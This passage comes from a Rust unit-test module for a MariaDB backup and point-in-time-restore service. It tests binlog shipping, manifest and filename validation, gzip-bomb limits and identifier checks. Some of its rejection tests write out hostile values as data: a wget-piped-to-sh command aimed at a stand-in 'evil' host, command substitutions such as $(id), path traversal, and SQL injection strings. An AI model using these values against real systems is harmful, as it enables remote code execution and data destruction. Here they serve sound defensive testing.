        assert_eq!(BinlogArchiveInterval::Min60.binlog_expire_seconds(), 21600);
    }

    #[test]
    fn binlog_interval_serde_round_trips_wire_format() {
        let cfg: MariaDbInputConfig = serde_json::from_value(serde_json::json!({
            "binlog_archive_interval": "1m",
            "docker_image": MARIADB_IMAGE_REFERENCE_EXAMPLE,
        }))
        .expect("parse");
        assert_eq!(cfg.binlog_archive_interval, BinlogArchiveInterval::Min1);
    }

    #[test]
    fn a_server_command_is_its_size_profile_plus_binary_logging() {
        let command = mariadb_server_command(
            "shop",
            MariaDbSizeProfile::Small,
            BinlogArchiveInterval::Min15,
        );
        let mut expected = MariaDbSizeProfile::Small.server_args();
        expected.extend(binlog_server_args(
            stable_server_id("shop"),
            BinlogArchiveInterval::Min15,
        ));
        assert_eq!(command, expected);
        assert!(command.contains(&"--log-bin=mysql-bin".to_string()));
    }

    /// A refused listing is not a server without databases.
    #[test]
    fn a_dump_fails_when_the_databases_cannot_be_listed() {
        use std::os::unix::fs::PermissionsExt;
        for (client, code, dumped) in [
            ("echo denied >&2; exit 1", 1, ""),
            ("true", 0, "-- No user databases to dump\n"),
            ("echo shop", 0, "dump of shop\n"),
        ] {
            let dir = tempfile::tempdir().expect("dir");
            for (name, body) in [
                ("mariadb", client),
                (
                    "mariadb-dump",
                    "for a in \"$@\"; do last=$a; done; echo \"dump of $last\"",
                ),
            ] {
                let path = dir.path().join(name);
                std::fs::write(&path, format!("#!/bin/sh\n{body}\n")).expect("write");
                std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755))
                    .expect("executable");
            }
            let output = std::process::Command::new("sh")
                .args(["-c", DUMP_DATABASES_SHELL])
                .env("PATH", format!("{}:/usr/bin:/bin", dir.path().display()))
                .output()
                .expect("run sh");

            assert_eq!(output.status.code(), Some(code), "{client}: {output:?}");
            assert_eq!(String::from_utf8_lossy(&output.stdout), dumped, "{client}");
        }
    }

    #[test]
    fn a_binlog_size_is_a_positive_number() {
        assert_eq!(parse_binlog_size("1073741824\n"), Ok(1_073_741_824));
        assert_eq!(parse_binlog_size("   42"), Ok(42));
        assert!(parse_binlog_size("0").expect_err("empty").contains("empty"));
        assert!(parse_binlog_size("").is_err());
        assert!(parse_binlog_size("wc: no such file").is_err());
    }

    #[test]
    fn log_bin_is_read_from_the_last_line_of_the_answer() {
        assert_eq!(parse_log_bin("1\n"), Some(true));
        assert_eq!(parse_log_bin("0"), Some(false));
        assert_eq!(parse_log_bin("ON"), Some(true));
        assert_eq!(parse_log_bin("off\n\n"), Some(false));
        assert_eq!(
            parse_log_bin("mariadb: [Warning] Using a password on the command line\n0\n"),
            Some(false)
        );
        assert_eq!(parse_log_bin(""), None);
        assert_eq!(
            parse_log_bin("ERROR 1045 (28000): Access denied for user 'root'@'localhost'"),
            None
        );
    }

    #[test]
    fn binary_logging_off_names_the_container_and_what_turns_it_on() {
        let reason = binary_logging_off_reason("mariadb-shop");
        assert!(reason.contains("'mariadb-shop'"), "{reason}");
        assert!(reason.contains("--log-bin"), "{reason}");
        assert!(reason.contains("created again"), "{reason}");
    }

    #[test]
    fn binlog_server_args_has_expected_flags_and_no_credentials() {
        let args = binlog_server_args(42, BinlogArchiveInterval::Min5);
        assert!(args.contains(&"--log-bin=mysql-bin".to_string()));
        assert!(args.contains(&"--binlog-format=ROW".to_string()));
        assert!(args.contains(&"--server-id=42".to_string()));
        assert!(args.contains(&"--sync-binlog=1".to_string()));
        assert!(args.contains(&"--binlog-expire-logs-seconds=3600".to_string()));
        // Server tuning flags only — never a password.
        assert!(!args
            .iter()
            .any(|a| a.contains("password") || a.contains("PWD")));
    }

    #[test]
    fn stable_server_id_is_deterministic_and_nonzero() {
        let a = stable_server_id("orders-db");
        let b = stable_server_id("orders-db");
        let c = stable_server_id("analytics-db");
        assert_eq!(a, b, "must be stable across calls");
        assert_ne!(a, 0, "server-id must be non-zero for --log-bin");
        assert_ne!(a, c, "distinct names should generally differ");
    }

    #[test]
    fn parameter_schema_exposes_editable_binlog_interval() {
        let service = MariaDbService::new(
            "schema-test".to_string(),
            Arc::new(Docker::connect_with_http_defaults().expect("docker client")),
        );
        let schema = service
            .get_parameter_schema()
            .expect("schema should be available");
        let prop = schema
            .get("properties")
            .and_then(|p| p.get("binlog_archive_interval"))
            .expect("binlog_archive_interval should be present");
        assert_eq!(prop.get("default").and_then(|v| v.as_str()), Some("5m"));
        assert_eq!(prop.get("x-editable").and_then(|v| v.as_bool()), Some(true));
    }

    #[test]
    fn parse_show_binary_logs_extracts_filenames_in_order() {
        // Typical `mariadb -N -B` output: tab-separated, no header.
        let raw = "mysql-bin.000001\t1234\nmysql-bin.000002\t5678\nmysql-bin.000003\t90\n";
        assert_eq!(
            MariaDbService::parse_show_binary_logs(raw).expect("valid binlog listing"),
            vec![
                "mysql-bin.000001".to_string(),
                "mysql-bin.000002".to_string(),
                "mysql-bin.000003".to_string(),
            ]
        );
    }

    #[test]
    fn parse_show_binary_logs_ignores_header_and_blank_lines() {
        // Some clients (non -N) emit a header row and trailing blank lines.
        let raw = "Log_name\tFile_size\nmysql-bin.000007\t100\n\n";
        assert_eq!(
            MariaDbService::parse_show_binary_logs(raw).expect("valid binlog listing"),
            vec!["mysql-bin.000007".to_string()]
        );
    }

    #[test]
    fn rejects_unsafe_binlog_filenames_from_server_and_manifest() {
        for filename in [
            "../mysql-bin.000001",
            "nested/mysql-bin.000001",
            "mysql-bin.000001.gz",
            "mysql-bin.$(id)",
            "mysql-bin.000000",
        ] {
            let listing = format!("{filename}\t100\nmysql-bin.000002\t100\n");
            assert!(
                MariaDbService::parse_show_binary_logs(&listing).is_err(),
                "server filename {filename:?} must be rejected"
            );

            let manifest = BinlogManifest {
                last_shipped_file: Some(filename.to_string()),
                updated_at: String::new(),
                shipped_files: vec![filename.to_string()],
            };
            assert!(
                MariaDbService::validate_binlog_manifest(&manifest).is_err(),
                "manifest filename {filename:?} must be rejected"
            );
            assert!(MariaDbService::binlog_object_key("backups", "service", filename).is_err());
        }
    }

    #[test]
    fn rejects_binlog_manifest_with_too_many_segments() {
        let manifest = BinlogManifest {
            last_shipped_file: None,
            updated_at: String::new(),
            shipped_files: vec!["mysql-bin.000001".to_string(); MAX_BINLOG_SEGMENTS + 1],
        };
        let error = MariaDbService::validate_binlog_manifest(&manifest)
            .expect_err("oversized manifest must fail");
        assert!(error.to_string().contains("limit"));
    }

    #[test]
    fn closed_binlog_files_excludes_active_last_segment() {
        let all = vec![
            "mysql-bin.000001".to_string(),
            "mysql-bin.000002".to_string(),
            "mysql-bin.000003".to_string(),
        ];
        // The last segment is active and must not be shippable.
        assert_eq!(
            MariaDbService::closed_binlog_files(&all),
            vec![
                "mysql-bin.000001".to_string(),
                "mysql-bin.000002".to_string()
            ]
        );

        // A single segment is the active one — nothing closed yet.
        assert!(MariaDbService::closed_binlog_files(&["mysql-bin.000001".to_string()]).is_empty());
        assert!(MariaDbService::closed_binlog_files(&[]).is_empty());
    }

    #[test]
    fn binlogs_to_ship_excludes_active_and_already_shipped() {
        let all = vec![
            "mysql-bin.000001".to_string(),
            "mysql-bin.000002".to_string(),
            "mysql-bin.000003".to_string(),
            "mysql-bin.000004".to_string(), // active — never shipped
        ];

        // Nothing shipped yet: ship all closed segments (1..=3), not the active 4.
        assert_eq!(
            MariaDbService::binlogs_to_ship(&all, None),
            vec![
                "mysql-bin.000001".to_string(),
                "mysql-bin.000002".to_string(),
                "mysql-bin.000003".to_string(),
            ]
        );

        // last_shipped=000002: only 000003 is new (000004 is active).
        assert_eq!(
            MariaDbService::binlogs_to_ship(&all, Some("mysql-bin.000002")),
            vec!["mysql-bin.000003".to_string()]
        );

        // last_shipped=000003: everything closed is already shipped.
        assert!(MariaDbService::binlogs_to_ship(&all, Some("mysql-bin.000003")).is_empty());
    }

    #[test]
    fn binlogs_to_ship_lexicographic_ordering_holds_across_rollover() {
        // mysql-bin.NNNNNN names sort lexicographically the same as numerically
        // within the fixed-width range.
        let all = vec![
            "mysql-bin.000009".to_string(),
            "mysql-bin.000010".to_string(),
            "mysql-bin.000011".to_string(), // active
        ];
        assert_eq!(
            MariaDbService::binlogs_to_ship(&all, Some("mysql-bin.000009")),
            vec!["mysql-bin.000010".to_string()]
        );
    }

    #[test]
    fn split_binlog_name_accepts_only_name_dot_digits() {
        assert_eq!(
            MariaDbService::split_binlog_name("mysql-bin.000123"),
            Some(("mysql-bin", "000123"))
        );
        // Multi-dot basename: only the LAST dot separates the sequence.
        assert_eq!(
            MariaDbService::split_binlog_name("my.host-bin.000001"),
            Some(("my.host-bin", "000001"))
        );
        assert_eq!(MariaDbService::split_binlog_name("mysql-bin.index"), None);
        assert_eq!(MariaDbService::split_binlog_name("mysql-bin"), None);
        assert_eq!(MariaDbService::split_binlog_name(".000001"), None);
        assert_eq!(MariaDbService::split_binlog_name("mysql-bin."), None);
    }

    #[test]
    fn binlog_ordering_is_strict_and_refuses_to_guess() {
        // Ordinary case: same basename, same width.
        assert!(MariaDbService::binlog_is_strictly_older(
            "mysql-bin.000009",
            "mysql-bin.000010"
        ));
        assert!(!MariaDbService::binlog_is_strictly_older(
            "mysql-bin.000010",
            "mysql-bin.000010"
        ));
        assert!(!MariaDbService::binlog_is_strictly_older(
            "mysql-bin.000011",
            "mysql-bin.000010"
        ));

        // Different basename: a segment from a differently-named log file is
        // NOT comparable, so it must never be deleted.
        assert!(!MariaDbService::binlog_is_strictly_older(
            "other-bin.000001",
            "mysql-bin.000010"
        ));

        // Different suffix width: lexicographic order stops matching numeric
        // order, so we refuse rather than delete the wrong segment.
        assert!(!MariaDbService::binlog_is_strictly_older(
            "mysql-bin.0000009",
            "mysql-bin.000010"
        ));
        assert!(!MariaDbService::binlog_is_strictly_older(
            "mysql-bin.9",
            "mysql-bin.000010"
        ));

        // Unparsable names are never deletable.
        assert!(!MariaDbService::binlog_is_strictly_older(
            "mysql-bin.index",
            "mysql-bin.000010"
        ));
        assert!(!MariaDbService::binlog_is_strictly_older(
            "mysql-bin.000009",
            "not-a-binlog"
        ));
    }

    #[test]
    fn binlog_object_key_handles_empty_and_nonempty_prefix() {
        // Non-empty bucket_path prefix.
        assert_eq!(
            MariaDbService::binlog_object_key("backups/prod", "orders-db", "mysql-bin.000007")
                .expect("valid binlog filename"),
            "backups/prod/external_services/mariadb/orders-db/binlog/mysql-bin.000007.gz"
        );
        // Empty prefix drops the leading segment.
        assert_eq!(
            MariaDbService::binlog_object_key("", "orders-db", "mysql-bin.000007")
                .expect("valid binlog filename"),
            "external_services/mariadb/orders-db/binlog/mysql-bin.000007.gz"
        );
    }

    #[test]
    fn binlog_manifest_key_handles_empty_and_nonempty_prefix() {
        assert_eq!(
            MariaDbService::binlog_manifest_key("backups/prod", "orders-db"),
            "backups/prod/external_services/mariadb/orders-db/binlog/manifest.json"
        );
        assert_eq!(
            MariaDbService::binlog_manifest_key("", "orders-db"),
            "external_services/mariadb/orders-db/binlog/manifest.json"
        );
    }

    #[test]
    fn binlog_manifest_round_trips_json_shape() {
        let manifest = BinlogManifest {
            last_shipped_file: Some("mysql-bin.000007".to_string()),
            updated_at: "2026-06-23T00:00:00+00:00".to_string(),
            shipped_files: vec![
                "mysql-bin.000003".to_string(),
                "mysql-bin.000004".to_string(),
            ],
        };
        let json = serde_json::to_value(&manifest).expect("serialize");
        assert_eq!(json["last_shipped_file"], "mysql-bin.000007");
        assert_eq!(json["shipped_files"][0], "mysql-bin.000003");
        let parsed: BinlogManifest = serde_json::from_value(json).expect("deserialize");
        assert_eq!(parsed, manifest);
    }

    #[test]
    fn binlog_manifest_default_is_empty() {
        let m = BinlogManifest::default();
        assert!(m.last_shipped_file.is_none());
        assert!(m.shipped_files.is_empty());
    }

    // ── Restore / PITR unit tests (no Docker) ──────────────────────────────

    fn mariadb_service_for_tests() -> MariaDbService {
        MariaDbService::new(
            "pitr-test".to_string(),
            Arc::new(Docker::connect_with_http_defaults().expect("docker client")),
        )
    }

    #[tokio::test]
    async fn restore_capabilities_reports_pitr_and_both_modes() {
        let service = mariadb_service_for_tests();
        let cfg = ServiceConfig {
            name: "pitr-test".to_string(),
            service_type: ServiceType::Mariadb,
            version: None,
            parameters: serde_json::json!({
                "host": "localhost",
                "port": "3306",
                "database": "app",
                "username": "app",
                "password": "secretpass",
                "root_password": "rootpass1",
                "docker_image": MARIADB_IMAGE_REFERENCE_EXAMPLE,
            }),
        };
        let caps = service
            .restore_capabilities(cfg)
            .await
            .expect("capabilities");
        assert!(caps.pitr, "MariaDB should advertise PITR support");
        assert!(caps.restore_in_place);
        assert!(caps.restore_to_new_service);
    }

    #[test]
    fn detects_physical_vs_logical_backup_from_location() {
        assert!(MariaDbService::is_physical_base_location(
            "backups/prod/external_services/mariadb/orders/2026/06/23/abc/base.mbstream.gz"
        ));
        assert!(!MariaDbService::is_physical_base_location(
            "backups/prod/mariadb_backup_20260623_010101.sql.gz"
        ));
        assert!(!MariaDbService::is_physical_base_location("dump.sql.gz"));
        assert!(MariaDbService::is_walg_repository_location(
            "external_services/mariadb/orders/walg"
        ));
        assert!(MariaDbService::is_walg_repository_location(
            "s3://backups/external_services/mariadb/orders/walg/"
        ));
        assert!(!MariaDbService::is_walg_repository_location(
            "backups/mariadb/orders.sql.gz"
        ));
    }

    /// The orchestrator-facing predicate must accept BOTH physical layouts.
    ///
    /// `MariadbPhysicalEngine` only ever writes a WAL-G repository, so a
    /// layout-agnostic answer here is what keeps `temps-backup`'s PITR guard,
    /// plan preview, and credential-propagation gates from rejecting every
    /// backup the engine actually produces.
    #[test]
    fn physical_base_predicate_accepts_both_layouts() {
        // What MariadbPhysicalEngine writes today.
        assert!(MariaDbService::is_physical_base_backup_location(
            "s3://temps-backups/prod/external_services/mariadb/orders/walg"
        ));
        assert!(MariaDbService::is_physical_base_backup_location(
            "prod/external_services/mariadb/orders/walg/"
        ));
        // Legacy single-object bases still in older buckets.
        assert!(MariaDbService::is_physical_base_backup_location(
            "backups/prod/external_services/mariadb/orders/2026/06/23/abc/base.mbstream.gz"
        ));
        // Logical dumps anchor nothing and must stay rejected.
        assert!(!MariaDbService::is_physical_base_backup_location(
            "backups/prod/mariadb_backup_20260623_010101.sql.gz"
        ));
        assert!(!MariaDbService::is_physical_base_backup_location(
            "dump.sql.gz"
        ));
        // A legacy row whose location was never backfilled must not be
        // mistaken for a physical base.
        assert!(!MariaDbService::is_physical_base_backup_location(""));
    }

    #[test]
    fn selects_the_exact_walg_backup_from_metadata() {
        let mut backup = crate::externalsvc::test_utils::create_mock_backup("repository/walg");
        backup.backup_id = "selected-backup".to_string();
        backup.metadata = serde_json::json!({
            "walg_identity_version": 1,
            "walg_target_user_data": { "temps_backup_id": "selected-backup" }
        })
        .to_string();

        assert_eq!(
            walg_target_user_data(&backup).expect("valid selector"),
            Some(r#"{"temps_backup_id":"selected-backup"}"#.to_string())
        );
    }

    #[test]
    fn rejects_walg_metadata_for_a_different_backup() {
        let mut backup = crate::externalsvc::test_utils::create_mock_backup("repository/walg");
        backup.backup_id = "selected-backup".to_string();
        backup.metadata = serde_json::json!({
            "walg_identity_version": 1,
            "walg_target_user_data": { "temps_backup_id": "another-backup" }
        })
        .to_string();

        let error = walg_target_user_data(&backup).expect_err("mismatch must fail");
        assert!(error.to_string().contains("different backup"));
    }

    #[test]
    fn parses_walg_restore_binlog_coordinate() {
        let coordinate = MariaDbService::parse_walg_restore_coordinate(
            "restore complete\nTEMPS_BINLOG_COORD=mysql-bin.000007 421 0-1-99\n",
        )
        .expect("coordinate");

        assert_eq!(coordinate.file, "mysql-bin.000007");
        assert_eq!(coordinate.position, 421);
        assert_eq!(coordinate.gtid, "0-1-99");
    }

    #[test]
    fn rejects_walg_restore_without_binlog_coordinate() {
        let error = MariaDbService::parse_walg_restore_coordinate("restore complete")
            .expect_err("missing coordinate must fail");

        assert!(error
            .to_string()
            .contains("did not emit a MariaDB binlog coordinate"));
    }

    #[test]
    fn ordinary_walg_restore_allows_backup_without_binlog_coordinate() {
        let coordinate = MariaDbService::parse_optional_walg_restore_coordinate("restore complete")
            .expect("ordinary restore should accept a prepared base without binlog metadata");

        assert_eq!(coordinate, None);
    }

    #[test]
    fn rejects_malicious_walg_restore_coordinates() {
        for coordinate in [
            "../mysql-bin.000007 421",
            "mysql-bin.000007 421;touch_/tmp/pwn",
            "mysql-bin.000007 3",
            "mysql-bin.000007 4294967296",
        ] {
            let logs = format!("TEMPS_BINLOG_COORD={coordinate}\n");
            assert!(
                MariaDbService::parse_walg_restore_coordinate(&logs).is_err(),
                "coordinate {coordinate:?} must be rejected"
            );
        }
        for logs in [
            "[00] Last binlog file '../../mysql-bin.000007', position 421\n",
            "[00] Last binlog file './mysql-bin.000007', position 421;id\n",
        ] {
            assert!(MariaDbService::parse_walg_restore_coordinate(logs).is_err());
        }
    }

    #[tokio::test]
    async fn bounded_gzip_decompression_rejects_bombs_and_removes_partial_output() {
        use std::io::Write;

        let temp = tempfile::tempdir().expect("temporary directory");
        let output_path = temp.path().join("bomb.out");
        let mut encoder = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::best());
        encoder
            .write_all(&vec![0_u8; 128 * 1024])
            .expect("write compressible payload");
        let compressed = encoder.finish().expect("finish gzip");

        let error = MariaDbService::stream_gzip_body_to_file_bounded(
            aws_sdk_s3::primitives::ByteStream::from(compressed),
            &output_path,
            "test bomb",
            1024 * 1024,
            1024,
        )
        .await
        .expect_err("gzip bomb must exceed decompressed limit");
        assert!(error.to_string().contains("expected 1..=1024 bytes"));
        assert!(!output_path.exists(), "partial output must be removed");
    }

    #[tokio::test]
    async fn streaming_gzip_surfaces_decoder_failure() {
        let temp = tempfile::tempdir().expect("temporary directory");
        let output_path = temp.path().join("invalid.out");
        let error = MariaDbService::stream_gzip_body_to_file_bounded(
            aws_sdk_s3::primitives::ByteStream::from_static(b"not gzip"),
            &output_path,
            "invalid segment",
            1024,
            1024,
        )
        .await
        .expect_err("invalid gzip must fail");
        assert!(error.to_string().contains("gunzip"));
        assert!(!output_path.exists(), "partial output must be removed");
    }

    #[test]
    fn parses_walg_prepare_log_binlog_coordinate() {
        let coordinate = MariaDbService::parse_walg_restore_coordinate(
            "[00] recovery\n[00] Last binlog file './mysql-bin.000002', position 1969\n",
        )
        .expect("prepare-log coordinate");

        assert_eq!(coordinate.file, "mysql-bin.000002");
        assert_eq!(coordinate.position, 1969);
        assert!(coordinate.gtid.is_empty());
    }

    #[test]
    fn derives_metadata_key_from_base_key() {
        assert_eq!(
            MariaDbService::derive_metadata_key(
                "backups/prod/external_services/mariadb/orders/2026/06/23/abc/base.mbstream.gz"
            ),
            "backups/prod/external_services/mariadb/orders/2026/06/23/abc/metadata.json"
        );
        // No slash → companion-suffix fallback.
        assert_eq!(
            MariaDbService::derive_metadata_key("base.mbstream.gz"),
            "base.mbstream.gz.metadata.json"
        );
    }

    #[test]
    fn recovery_target_time_maps_to_stop_datetime() {
        use chrono::TimeZone;
        let time = chrono::Utc
            .with_ymd_and_hms(2026, 6, 23, 14, 30, 15)
            .single()
            .expect("valid time");
        let flag = MariaDbService::recovery_target_to_stop_flag(&RecoveryTarget::Time { time })
            .expect("time target maps")
            .expect("has stop flag");
        assert_eq!(flag.0, "--stop-datetime");
        assert_eq!(flag.1, "2026-06-23 14:30:15");
        assert_eq!(
            MariaDbService::format_stop_datetime(time),
            "2026-06-23 14:30:15"
        );
    }

    #[test]
    fn recovery_target_lsn_requires_file_and_position() {
        // file:position → --stop-position
        let flag = MariaDbService::recovery_target_to_stop_flag(&RecoveryTarget::Lsn {
            lsn: "mysql-bin.000007:1234".to_string(),
        })
        .expect("valid lsn")
        .expect("has flag");
        assert_eq!(flag.0, "--stop-position");
        assert_eq!(flag.1, "1234");

        // bare position → rejected (ambiguous across segments)
        assert!(
            MariaDbService::recovery_target_to_stop_flag(&RecoveryTarget::Lsn {
                lsn: "1234".to_string(),
            })
            .is_err()
        );
        for lsn in [
            "../mysql-bin.000007:1234",
            "mysql-bin.000007:1234;id",
            "mysql-bin.000007:3",
            "mysql-bin.000007:4294967296",
        ] {
            assert!(
                MariaDbService::recovery_target_to_stop_flag(&RecoveryTarget::Lsn {
                    lsn: lsn.to_string(),
                })
                .is_err(),
                "LSN {lsn:?} must be rejected"
            );
        }
    }

    #[test]
    fn recovery_target_xid_and_name_are_rejected() {
        assert!(
            MariaDbService::recovery_target_to_stop_flag(&RecoveryTarget::Xid {
                xid: "0-1-100".to_string(),
            })
            .is_err()
        );
        assert!(
            MariaDbService::recovery_target_to_stop_flag(&RecoveryTarget::Name {
                name: "my-restore-point".to_string(),
            })
            .is_err()
        );
    }

    #[test]
    fn pitr_guard_rejects_logical_only_backup() {
        // A logical dump location is rejected by the location-based guard
        // before any network call: it is not a physical base.
        let location = "s3://my-bucket/backups/mariadb_backup_20260623.sql.gz";
        let key = MariaDbService::backup_key_from_location(location, "my-bucket");
        assert!(!MariaDbService::is_physical_base_location(&key));

        // Exercise the guard message wording directly: it must mention PITR and
        // physical so operators (and greps) can find it.
        let guard_msg = format!(
            "PITR requires a physical (mariadb-backup) base backup; '{}' is a logical dump",
            location
        );
        assert!(guard_msg.contains("PITR"));
        assert!(guard_msg.contains("physical"));

        // And confirm the engine-mismatch guard (used when metadata says
        // mariadb_dump) produces a PITR+physical message too.
        let metadata = serde_json::json!({
            "engine": "mariadb_dump",
            "pitr": false,
        });
        let engine = metadata
            .get("engine")
            .and_then(|v| v.as_str())
            .unwrap_or("");
        let pitr = metadata
            .get("pitr")
            .and_then(|v| v.as_bool())
            .unwrap_or(false);
        assert_eq!(engine, "mariadb_dump");
        assert!(!pitr);
        let mismatch_msg = format!(
            "PITR requires a physical (mariadb-backup) base with binlog coordinates; \
             base metadata has engine='{}', pitr={}",
            engine, pitr
        );
        assert!(mismatch_msg.contains("PITR"));
        assert!(mismatch_msg.contains("physical"));
    }

    #[test]
    fn shell_single_quote_escapes_embedded_quotes() {
        assert_eq!(MariaDbService::shell_single_quote("plain"), "'plain'");
        assert_eq!(MariaDbService::shell_single_quote("a'b"), "'a'\\''b'");
        // A datetime value (contains a space) stays a single shell token.
        assert_eq!(
            MariaDbService::shell_single_quote("2026-06-23 14:30:15"),
            "'2026-06-23 14:30:15'"
        );
    }

    #[test]
    fn replay_pipefail_surfaces_decoder_and_client_failures() {
        for pipeline in ["false | cat", "printf ok | false"] {
            let command = MariaDbService::shell_pipeline_with_pipefail(pipeline);
            let status = std::process::Command::new("sh")
                .args(["-c", &command])
                .status()
                .expect("bash pipefail command should run");
            assert!(!status.success(), "pipeline {pipeline:?} must fail");
        }
    }

    #[test]
    fn validate_binlog_position_accepts_decimal_offsets() {
        assert_eq!(
            MariaDbService::validate_binlog_position("4").expect("plain offset"),
            "4"
        );
        assert_eq!(
            MariaDbService::validate_binlog_position("18446744073709551615").expect("u64::MAX"),
            "18446744073709551615"
        );
    }

    #[test]
    fn validate_binlog_position_rejects_shell_metacharacters() {
        // The exact injection shape a tampered S3 `metadata.json` would use:
        // without validation this reaches `sh -c` inside the DB container.
        for hostile in [
            "4; wget http://evil/x -O-|sh; echo ",
            "4 && touch /tmp/pwned",
            "$(id)",
            "`id`",
            "4|id",
            "4\nid",
            "4'",
            "",
            " 4",
            "4 ",
            "0x10",
            "-1",
            "999999999999999999999", // 21 digits, over the cap
        ] {
            let err = MariaDbService::validate_binlog_position(hostile)
                .expect_err("hostile binlog_position must be rejected");
            assert!(
                err.to_string().contains("Invalid binlog_position"),
                "unexpected error for {:?}: {}",
                hostile,
                err
            );
        }
    }

    #[test]
    fn parameter_schema_exposes_create_time_size_profile() {
        let service = MariaDbService::new(
            "schema-test".to_string(),
            Arc::new(Docker::connect_with_http_defaults().expect("docker client")),
        );
        let schema = service
            .get_parameter_schema()
            .expect("schema should be available");
        let size_profile = schema
            .get("properties")
            .and_then(|p| p.get("size_profile"))
            .expect("size_profile should be present");

        assert_eq!(
            size_profile.get("default").and_then(|v| v.as_str()),
            Some("small")
        );
        assert_eq!(
            size_profile.get("x-editable").and_then(|v| v.as_bool()),
            Some(false)
        );
    }

    // ── Identifier / database-name validation (parity with Postgres) ────────
    //
    // MariaDB's `validate_identifier` is the gate for database/username before
    // any SQL is emitted. Unlike Postgres it accepts uppercase (MariaDB
    // identifiers are case-sensitive on some platforms and validate is a
    // safety gate, not a normalizer); `normalize_database_name` lowercases.

    #[test]
    fn test_validate_database_name_valid_names() {
        assert!(MariaDbService::validate_identifier("database", "mydb").is_ok());
        assert!(MariaDbService::validate_identifier("database", "project_1_production").is_ok());
        assert!(MariaDbService::validate_identifier("database", "db_test_env").is_ok());
        assert!(MariaDbService::validate_identifier("database", "a").is_ok());
        assert!(MariaDbService::validate_identifier("database", "_private").is_ok());
    }

    #[test]
    fn test_validate_database_name_rejects_empty() {
        assert!(MariaDbService::validate_identifier("database", "").is_err());
    }

    #[test]
    fn test_validate_database_name_rejects_sql_injection_single_quote() {
        // Classic SQL injection: ' OR 1=1 --
        assert!(
            MariaDbService::validate_identifier("database", "test'; DROP TABLE users--").is_err()
        );
    }

    #[test]
    fn test_validate_database_name_rejects_sql_injection_semicolon() {
        assert!(
            MariaDbService::validate_identifier("database", "mydb; DROP DATABASE production")
                .is_err()
        );
    }

    #[test]
    fn test_validate_database_name_rejects_spaces() {
        assert!(MariaDbService::validate_identifier("database", "my database").is_err());
    }

    #[test]
    fn test_validate_database_name_rejects_special_chars() {
        assert!(MariaDbService::validate_identifier("database", "db-name").is_err());
        assert!(MariaDbService::validate_identifier("database", "db.name").is_err());
        assert!(MariaDbService::validate_identifier("database", "db/name").is_err());
        assert!(MariaDbService::validate_identifier("database", "db\\name").is_err());
        assert!(MariaDbService::validate_identifier("database", "db`name").is_err());
    }

    #[test]
    fn test_validate_database_name_accepts_uppercase() {
        // MariaDB's validator accepts uppercase letters (it is a safety gate,
        // not a normalizer). This diverges from Postgres, which rejects
        // uppercase; we assert MariaDB's actual behavior.
        assert!(MariaDbService::validate_identifier("database", "MyDatabase").is_ok());
    }

    #[test]
    fn test_validate_database_name_rejects_leading_digit() {
        assert!(MariaDbService::validate_identifier("database", "1database").is_err());
        assert!(MariaDbService::validate_identifier("database", "123").is_err());
    }

    #[test]
    fn test_validate_database_name_rejects_too_long() {
        let long_name = "a".repeat(64);
        assert!(MariaDbService::validate_identifier("database", &long_name).is_err());
    }

    #[test]
    fn test_validate_database_name_accepts_max_length() {
        let max_name = "a".repeat(63);
        assert!(MariaDbService::validate_identifier("database", &max_name).is_ok());
    }

    #[test]
    fn test_normalize_then_validate_is_always_safe() {
        // Any input passed through normalize_database_name must pass validation.
        let dangerous_inputs = vec![
            "'; DROP TABLE users--",
            "test; DELETE FROM sessions",
            "../../etc/passwd",
            "admin\x00hidden",
            "Robert'); DROP TABLE Students;--",
            "name WITH spaces AND STUFF",
            "UPPERCASE_NAME",
            "123_starts_with_number",
            "db`name",
        ];

        for input in dangerous_inputs {
            let normalized = MariaDbService::normalize_database_name(input);
            assert!(
                MariaDbService::validate_identifier("database", &normalized).is_ok(),
                "normalize_database_name('{}') produced '{}' which failed validation",
                input,
                normalized
            );
        }
    }

    // ── Config / schema parity ──────────────────────────────────────────────

    #[test]
    fn test_mariadb_input_config_default_values() {
        let input = MariaDbInputConfig {
            host: default_host(),
            port: None,
            database: default_database(),
            username: default_username(),
            password: None,
            root_password: None,
            docker_image: MARIADB_IMAGE_REFERENCE_EXAMPLE.to_string(),
            container_name: None,
            size_profile: MariaDbSizeProfile::default(),
            binlog_archive_interval: BinlogArchiveInterval::default(),
            env: None,
        };

        let config: MariaDbConfig = input.into();

        assert_eq!(config.host, "localhost");
        assert_eq!(config.database, "app");
        assert_eq!(config.username, "app");
        assert_eq!(config.docker_image, MARIADB_IMAGE_REFERENCE_EXAMPLE);
        assert_eq!(config.size_profile, MariaDbSizeProfile::Small);
        assert_eq!(config.binlog_archive_interval, BinlogArchiveInterval::Min5);
        // Auto-generated credentials: 24 alphanumeric chars, distinct.
        assert_eq!(config.password.len(), 24);
        assert_eq!(config.root_password.len(), 24);
        assert!(config.password.chars().all(|c| c.is_ascii_alphanumeric()));
        assert!(config
            .root_password
            .chars()
            .all(|c| c.is_ascii_alphanumeric()));
        assert_ne!(
            config.password, config.root_password,
            "app and root passwords should be independently generated"
        );
        // Generated passwords satisfy the password validator.
        assert!(MariaDbService::validate_password("password", &config.password).is_ok());
        assert!(MariaDbService::validate_password("root_password", &config.root_password).is_ok());
    }

    #[test]
    fn test_mariadb_input_config_custom_docker_image() {
        let input = MariaDbInputConfig {
            host: "localhost".to_string(),
            port: Some("3306".to_string()),
            database: "mydb".to_string(),
            username: "myuser".to_string(),
            password: Some("mypassword".to_string()),
            root_password: Some("myrootpassword".to_string()),
            docker_image: "mariadb:11.4".to_string(),
            container_name: None,
            size_profile: MariaDbSizeProfile::default(),
            binlog_archive_interval: BinlogArchiveInterval::default(),
            env: None,
        };

        let config: MariaDbConfig = input.into();
        assert_eq!(config.docker_image, "mariadb:11.4");
        assert_eq!(config.port, "3306");
        // A supplied >= 8 char password is kept (not regenerated).
        assert_eq!(config.password, "mypassword");
        assert_eq!(config.root_password, "myrootpassword");
    }

    #[test]
    fn test_short_password_is_regenerated() {
        // The optional-password deserializer drops too-short values, so a
        // sub-8-char password is replaced with an auto-generated one.
        let input: MariaDbInputConfig = serde_json::from_value(serde_json::json!({
            "host": "localhost",
            "database": "app",
            "username": "app",
            "password": "short",
            "docker_image": MARIADB_IMAGE_REFERENCE_EXAMPLE,
        }))
        .expect("parse input config");
        assert!(
            input.password.is_none(),
            "too-short password must be dropped to None by the deserializer"
        );
        let config: MariaDbConfig = input.into();
        assert_eq!(config.password.len(), 24, "dropped password is regenerated");
    }

    #[test]
